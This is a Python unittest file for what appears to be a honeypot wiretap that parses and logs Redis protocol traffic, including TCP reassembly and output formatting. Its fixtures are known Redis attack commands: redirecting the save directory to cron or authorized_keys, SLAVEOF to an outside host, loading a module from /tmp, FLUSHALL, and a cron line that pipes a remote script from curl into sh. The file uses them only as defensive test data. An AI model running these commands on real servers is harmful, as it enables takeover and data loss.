"""Tests for hp2/victim/redis-wiretap.py: RESP and inline parsing, TCP reassembly, output format."""

import importlib.util
import pathlib
import socket
import struct
import unittest

_path = pathlib.Path(__file__).resolve().parents[1] / "hp2" / "victim" / "redis-wiretap.py"
_spec = importlib.util.spec_from_file_location("redis_wiretap", _path)
rw = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(rw)


def resp(*args):
    out = b"*%d\r\n" % len(args)
    for a in args:
        a = a if isinstance(a, bytes) else a.encode()
        out += b"$%d\r\n%s\r\n" % (len(a), a)
    return out


def ip_tcp(src, sport, seq, payload=b"", flags=0x18, dport=6379):
    tcp = struct.pack("!HHIIBBHHH", sport, dport, seq, 0, 5 << 4, flags, 65535, 0, 0) + payload
    total = 20 + len(tcp)
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total, 0, 0, 64, 6, 0,
                     socket.inet_aton(src), socket.inet_aton("10.20.0.20"))
    return ip + tcp


class Parse(unittest.TestCase):
    def test_resp_array(self):
        cmds, used = rw.parse(resp("CONFIG", "SET", "dir", "/var/spool/cron"))
        self.assertEqual(cmds, [[b"CONFIG", b"SET", b"dir", b"/var/spool/cron"]])

    def test_incomplete_waits(self):
        data = resp("SLAVEOF", "198.51.100.9", "8886")
        cmds, used = rw.parse(data[:-3])
        self.assertEqual((cmds, used), ([], 0))

    def test_pipeline_and_inline(self):
        data = resp("INFO") + b"config set dbfilename authorized_keys\r\n" + resp("PING")
        cmds, used = rw.parse(data)
        self.assertEqual(cmds, [[b"INFO"], [b"config", b"set", b"dbfilename", b"authorized_keys"], [b"PING"]])
        self.assertEqual(used, len(data))

    def test_binary_bulk(self):
        payload = b"\n\n*/1 * * * * curl -s http://x/a.sh|sh\n\n\x00\xff"
        cmds, _ = rw.parse(resp(b"SET", b"x", payload))
        self.assertEqual(cmds[0][2], payload)

    def test_garbage_raises(self):
        with self.assertRaises(ValueError):
            rw.parse(b"*2\r\n:5\r\n")


class Format(unittest.TestCase):
    def test_monitor_style(self):
        line = rw.format_line(1764268800.5, "203.0.113.7", 51234, [b"MODULE", b"LOAD", b"/tmp/a b.so"])
        self.assertEqual(line, '1764268800.500000 [0 203.0.113.7:51234] "MODULE" "LOAD" "/tmp/a b.so"')

    def test_escapes_and_caps(self):
        line = rw.format_line(1.0, "1.2.3.4", 1, [b'a"\\\n\x01', b"x" * 300])
        self.assertIn(r'"a\"\\\n\x01"', line)
        self.assertIn("...(300 bytes)", line)


class Reassembly(unittest.TestCase):
    def setUp(self):
        self.lines = []
        self.tap = rw.Tap(self.lines.append)

    def test_split_across_packets_and_retransmit(self):
        data = resp("CONFIG", "SET", "dir", "/var/spool/cron/crontabs")
        self.tap.packet(ip_tcp("203.0.113.7", 40000, 1000, flags=0x02), now=1.0)        # SYN
        self.tap.packet(ip_tcp("203.0.113.7", 40000, 1001, data[:10]), now=1.0)
        self.tap.packet(ip_tcp("203.0.113.7", 40000, 1001, data[:10]), now=1.0)        # retransmission
        self.tap.packet(ip_tcp("203.0.113.7", 40000, 1011, data[10:]), now=1.0)
        self.assertEqual(self.lines, ['1.000000 [0 203.0.113.7:40000] "CONFIG" "SET" "dir" "/var/spool/cron/crontabs"'])

    def test_other_ports_ignored(self):
        self.tap.packet(ip_tcp("203.0.113.7", 40000, 1, resp("PING"), dport=22))
        self.assertEqual(self.lines, [])

    def test_mid_connection_and_fin(self):
        self.tap.packet(ip_tcp("198.51.100.1", 5555, 77, resp("FLUSHALL"), flags=0x19), now=2.0)  # data + FIN
        self.assertEqual(self.lines, ['2.000000 [0 198.51.100.1:5555] "FLUSHALL"'])
        self.assertEqual(self.tap.flows, {})

    def test_gap_resyncs(self):
        self.tap.packet(ip_tcp("203.0.113.8", 1, 100, flags=0x02))
        self.tap.packet(ip_tcp("203.0.113.8", 1, 101, b"*1\r\n$4\r\nPI"))
        self.tap.packet(ip_tcp("203.0.113.8", 1, 500, resp("INFO")))                    # bytes lost before this
        self.assertEqual(len(self.lines), 1)
        self.assertTrue(self.lines[0].endswith('"INFO"'))

    def test_garbage_logged_not_crashing(self):
        self.tap.packet(ip_tcp("203.0.113.9", 2, 1, b"*2\r\n:5\r\n"))
        self.assertIn('"<unparsed>"', self.lines[0])


if __name__ == "__main__":
    unittest.main()
